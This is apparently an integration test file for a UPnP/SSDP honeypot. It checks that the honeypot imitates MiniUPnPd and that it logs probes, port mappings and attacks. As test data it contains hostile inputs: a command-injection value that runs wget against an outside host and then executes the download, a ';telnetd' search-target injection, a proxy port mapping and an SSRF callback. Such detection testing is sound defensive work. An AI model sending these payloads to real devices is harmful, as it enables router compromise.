"""The UPnP honeypot against hand-made datagrams and HTTP requests."""

import asyncio
import http.client
import socket
from dataclasses import dataclass
from xml.etree import ElementTree

from honeypot.network.udp import UDPListener
from honeypot.telemetry.events import EventType, Transport
from tests.integration.conftest import PluginStarter, RunningPlugin

CONNECTION = "urn:schemas-upnp-org:service:WANIPConnection:1"
ROUTER_ID = "5f0e4a3c-1111-4222-8333-0123456789ab"
# The probe of nmap's upnp-info script.
NMAP_PROBE = (
    b"M-SEARCH * HTTP/1.1\r\nHost:239.255.255.250:1900\r\nST:upnp:rootdevice\r\n"
    b'Man:"ssdp:discover"\r\nMX:3\r\n\r\n'
)


def search(target: str, extra: str = "") -> bytes:
    return (
        "M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\n"
        f'MAN: "ssdp:discover"\r\nMX: 2\r\nST: {target}\r\n{extra}\r\n'
    ).encode()


async def datagram(running: RunningPlugin, data: bytes, *, wait: float = 0.3) -> list[bytes]:
    """Send one datagram and collect the answers."""

    def exchange() -> list[bytes]:
        answers = []
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as client:
            client.settimeout(wait)
            client.sendto(data, ("127.0.0.1", running.port(UDPListener)))
            while True:
                try:
                    answers.append(client.recv(65535))
                except TimeoutError:
                    return answers

    return await asyncio.to_thread(exchange)


@dataclass
class Reply:
    status: int
    headers: dict[str, str]
    body: bytes

    def value(self, name: str) -> str | None:
        root = ElementTree.fromstring(self.body)  # noqa: S314
        for element in root.iter():
            if element.tag.rpartition("}")[2] == name:
                return element.text or ""
        return None


async def request(
    running: RunningPlugin,
    method: str,
    path: str,
    body: bytes | None = None,
    headers: dict[str, str] | None = None,
) -> Reply:
    def exchange() -> Reply:
        client = http.client.HTTPConnection("127.0.0.1", running.port(), timeout=5)
        try:
            client.request(method, path, body, headers or {})
            response = client.getresponse()
            names = {name.lower(): value for name, value in response.getheaders()}
            return Reply(response.status, names, response.read())
        finally:
            client.close()

    return await asyncio.to_thread(exchange)


async def call(
    running: RunningPlugin, action: str, *, path: str = "/ctl/IPConn", **arguments: str
) -> Reply:
    fields = "".join(f"<{name}>{value}</{name}>" for name, value in arguments.items())
    body = (
        '<?xml version="1.0"?>'
        '<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body>'
        f'<u:{action} xmlns:u="{CONNECTION}">{fields}</u:{action}></s:Body></s:Envelope>'
    )
    headers = {"SOAPAction": f'"{CONNECTION}#{action}"', "Content-Type": "text/xml"}
    return await request(running, "POST", path, body.encode(), headers)


def mapping(client: str = "192.168.1.5", port: str = "4444") -> dict[str, str]:
    return {
        "NewRemoteHost": "",
        "NewExternalPort": port,
        "NewProtocol": "TCP",
        "NewInternalPort": "22",
        "NewInternalClient": client,
        "NewEnabled": "1",
        "NewPortMappingDescription": "x",
        "NewLeaseDuration": "0",
    }


def rule_ids(running: RunningPlugin, event_type: EventType) -> list[str]:
    return [event.data["rule_id"] for event in running.events(event_type)]


async def test_a_search_finds_the_router(start_plugin: PluginStarter) -> None:
    settings = {"uuid": ROUTER_ID, "advertised_address": "198.51.100.7"}
    upnp = await start_plugin("upnp", settings)
    (answer,) = await datagram(upnp, NMAP_PROBE)
    assert len(answer) <= 3 * len(NMAP_PROBE)
    assert answer.decode() == (
        "HTTP/1.1 200 OK\r\n"
        "CACHE-CONTROL: max-age=120\r\n"
        "ST: upnp:rootdevice\r\n"
        f"USN: uuid:{ROUTER_ID}::upnp:rootdevice\r\n"
        "EXT:\r\n"
        "SERVER: Linux/3.4.11 UPnP/1.0 MiniUPnPd/1.7\r\n"
        f"LOCATION: http://198.51.100.7:{upnp.port()}/rootDesc.xml\r\n"
        "\r\n"
    )
    await upnp.flush()
    (event,) = upnp.events(EventType.REQUEST_RECEIVED)
    assert event.transport == Transport.UDP
    assert event.protocol == "ssdp"
    assert event.data["method"] == "M-SEARCH"
    assert event.data["target"] == "*"
    assert event.data["host"] == "239.255.255.250:1900"
    (found,) = upnp.events(EventType.SERVICE_ENUMERATED)
    assert (found.data["rule_id"], found.data["resource"]) == ("ssdp-search", "upnp:rootdevice")
    assert upnp.events(EventType.EXPLOIT_ATTEMPT) == []


async def test_answers_stay_within_the_byte_budget(start_plugin: PluginStarter) -> None:
    upnp = await start_plugin("upnp", {"advertised_port": 80})
    probe = search("ssdp:all")
    answers = await datagram(upnp, probe)
    assert len(answers) == 1
    assert sum(map(len, answers)) <= 3 * len(probe)
    assert b"LOCATION: http://192.168.1.1:80/rootDesc.xml\r\n" in answers[0]
    # A long request pays for every answer.
    padded = search("ssdp:all", f"X-Padding: {'a' * 1000}\r\n")
    assert len(await datagram(upnp, padded)) == 10
    # Searches for something else get no answer.
    assert await datagram(upnp, search("urn:dial-multiscreen-org:service:dial:1")) == []
    await upnp.flush()
    tags = [
        {tag for tag in event.tags if tag.startswith("ssdp:")}
        for event in upnp.events(EventType.REQUEST_RECEIVED)
    ]
    assert tags == [{"ssdp:limited"}, set(), set()]


async def test_a_tiny_search_pays_for_no_answer(start_plugin: PluginStarter) -> None:
    # On its own, as a client that gets the port of an earlier one also gets its budget.
    upnp = await start_plugin("upnp")
    assert await datagram(upnp, b"M-SEARCH * HTTP/1.1\r\nST: ssdp:all\r\n\r\n") == []
    await upnp.flush()
    assert "ssdp:suppressed" in upnp.events(EventType.REQUEST_RECEIVED)[0].tags


async def test_other_datagrams_get_no_answer(start_plugin: PluginStarter) -> None:
    upnp = await start_plugin("upnp")
    for data in (
        b"NOTIFY * HTTP/1.1\r\nNT: upnp:rootdevice\r\nNTS: ssdp:alive\r\n\r\n",
        b"M-SEARCH * HTTP/1.1\r\nMAN: x\r\n\r\n",
        b"HTTP/1.1 200 OK\r\nST: upnp:rootdevice\r\n\r\n",
        b"\x00\x01",
    ):
        assert await datagram(upnp, data, wait=0.1) == []
    await upnp.flush()
    methods = [event.data["method"] for event in upnp.events(EventType.REQUEST_RECEIVED)]
    assert methods == ["NOTIFY", "M-SEARCH"]
    reasons = [event.data["reason"] for event in upnp.events(EventType.PROTOCOL_VIOLATION)]
    assert reasons == ["ssdp_unexpected_response", "ssdp_malformed"]


async def test_attacks_on_the_search_target(start_plugin: PluginStarter) -> None:
    upnp = await start_plugin("upnp")
    await datagram(upnp, search("uuid:schemas:device:" + "A" * 300), wait=0.1)
    await datagram(upnp, search("urn:device:1;telnetd"), wait=0.1)
    await upnp.flush()
    assert rule_ids(upnp, EventType.EXPLOIT_ATTEMPT) == [
        "ssdp-long-search-target",
        "ssdp-command-injection",
    ]
    finding = upnp.events(EventType.EXPLOIT_ATTEMPT)[0]
    related = upnp.events(EventType.REQUEST_RECEIVED)[0]
    assert finding.data["related_event_id"] == str(related.event_id)


async def test_a_client_can_follow_the_description(start_plugin: PluginStarter) -> None:
    upnp = await start_plugin("upnp", {"external_address": "198.51.100.24"})
    description = await request(upnp, "GET", "/rootDesc.xml")
    assert description.status == 200
    assert description.headers["server"] == "Linux/3.4.11 UPnP/1.0 MiniUPnPd/1.7"
    space = "{urn:schemas-upnp-org:device-1-0}"
    services = list(ElementTree.fromstring(description.body).iter(f"{space}service"))  # noqa: S314
    assert len(services) == 3
    for service in services:
        path = service.findtext(f"{space}SCPDURL")
        assert path is not None
        assert (await request(upnp, "GET", path)).status == 200
    control = services[-1].findtext(f"{space}controlURL")
    assert control is not None
    answer = await call(upnp, "GetExternalIPAddress", path=control)
    assert answer.status == 200
    assert answer.value("NewExternalIPAddress") == "198.51.100.24"
    entry = await call(upnp, "GetGenericPortMappingEntry", NewPortMappingIndex="0")
    assert entry.value("NewInternalClient") == "192.168.1.64"
    await upnp.flush()
    assert rule_ids(upnp, EventType.SERVICE_ENUMERATED) == [
        "upnp-description",
        "upnp-external-address",
        "upnp-mapping-list",
    ]
    # Ordinary use of the protocol is not mistaken for an attack.
    assert upnp.events(EventType.EXPLOIT_ATTEMPT) == []


async def test_port_mappings_are_kept_per_source(start_plugin: PluginStarter) -> None:
    upnp = await start_plugin("upnp", {"port_mappings": []})
    assert (await call(upnp, "AddPortMapping", **mapping())).status == 200
    assert (await call(upnp, "AddPortMapping", **mapping("203.0.113.9", "4445"))).status == 200
    second = await call(upnp, "GetGenericPortMappingEntry", NewPortMappingIndex="1")
    assert second.value("NewInternalClient") == "203.0.113.9"
    key = {"NewRemoteHost": "", "NewExternalPort": "4444", "NewProtocol": "TCP"}
    assert (await call(upnp, "DeletePortMapping", **key)).status == 200
    missing = await call(upnp, "DeletePortMapping", **key)
    assert (missing.status, missing.value("errorCode")) == (500, "714")
    await upnp.flush()
    assert rule_ids(upnp, EventType.EXPLOIT_ATTEMPT) == ["upnp-port-mapping", "upnp-proxy-mapping"]
    proxy = upnp.events(EventType.EXPLOIT_ATTEMPT)[1]
    assert proxy.data["evidence"] == "TCP 4445 -> 203.0.113.9:22"
    command = upnp.events(EventType.COMMAND_EXECUTED)[0].data["command"]
    assert command.startswith("AddPortMapping NewRemoteHost=, NewExternalPort=4444, ")


async def test_exploits_are_recorded_on_any_path(start_plugin: PluginStarter) -> None:
    upnp = await start_plugin("upnp")
    payload = "`cd /tmp;wget http://203.0.113.9/m;sh m`"
    reply = await call(upnp, "AddPortMapping", path="/picsdesc.xml", **mapping(payload))
    assert reply.status == 404
    await upnp.flush()
    rules = rule_ids(upnp, EventType.EXPLOIT_ATTEMPT)
    assert "upnp-command-injection" in rules
    assert "cmdi-chained-command" in rules


async def test_control_errors(start_plugin: PluginStarter) -> None:
    upnp = await start_plugin("upnp", {"max_body_bytes": 2048})
    unknown = await call(upnp, "Reboot")
    assert (unknown.status, unknown.value("errorCode")) == (500, "401")
    other_service = await call(upnp, "GetExternalIPAddress", path="/ctl/L3F")
    assert other_service.value("errorCode") == "401"
    assert (await request(upnp, "POST", "/ctl/IPConn", b"x")).status == 400
    broken = {"SOAPAction": f'"{CONNECTION}#AddPortMapping"'}
    reply = await request(upnp, "POST", "/ctl/IPConn", b"<a>", broken)
    assert reply.value("errorCode") == "402"
    assert (await request(upnp, "POST", "/ctl/IPConn", b"x" * 4096)).status == 413
    assert (await request(upnp, "GET", "/")).status == 404
    assert (await request(upnp, "PUT", "/rootDesc.xml")).status == 501
    await upnp.flush()
    (violation,) = upnp.events(EventType.PROTOCOL_VIOLATION)
    assert violation.data["reason"] == "upnp_malformed_soap"


async def test_an_unreadable_request_gets_the_answer_of_miniupnpd(
    start_plugin: PluginStarter,
) -> None:
    upnp = await start_plugin("upnp")
    reader, writer = await asyncio.open_connection("127.0.0.1", upnp.port())
    writer.write(b"\r\n\r\n")
    answer = await asyncio.wait_for(reader.read(), 5)
    writer.close()
    await writer.wait_closed()
    assert answer.startswith(b" 501 Not Implemented\r\nContent-Type: text/html\r\n")
    assert b"Server: Linux/3.4.11 UPnP/1.0 MiniUPnPd/1.7\r\n" in answer
    await upnp.flush()
    (violation,) = upnp.events(EventType.PROTOCOL_VIOLATION)
    assert violation.data["reason"] == "malformed_request"


async def test_subscriptions(start_plugin: PluginStarter) -> None:
    upnp = await start_plugin("upnp")

    async def subscribe(method: str = "SUBSCRIBE", **headers: str) -> Reply:
        return await request(upnp, method, "/evt/IPConn", None, headers)

    own = await subscribe(CALLBACK="<http://127.0.0.1:9/events>", NT="upnp:event")
    assert own.status == 200
    assert own.headers["timeout"] == "Second-1800"
    subscription = own.headers["sid"]
    assert (await subscribe(SID=subscription)).headers["sid"] == subscription
    assert (await subscribe("UNSUBSCRIBE", SID=subscription)).status == 200
    assert (await subscribe("UNSUBSCRIBE")).status == 412
    assert (await subscribe(SID="x")).status == 412
    assert (await subscribe()).status == 412
    assert (await request(upnp, "SUBSCRIBE", "/evt/none")).status == 404
    foreign = await subscribe(CALLBACK="<http://203.0.113.9/>", NT="upnp:event")
    assert foreign.status == 412
    await upnp.flush()
    findings = {
        event.data["rule_id"]: event.data for event in upnp.events(EventType.EXPLOIT_ATTEMPT)
    }
    assert findings["upnp-callback-ssrf"]["evidence"] == "http://203.0.113.9/"
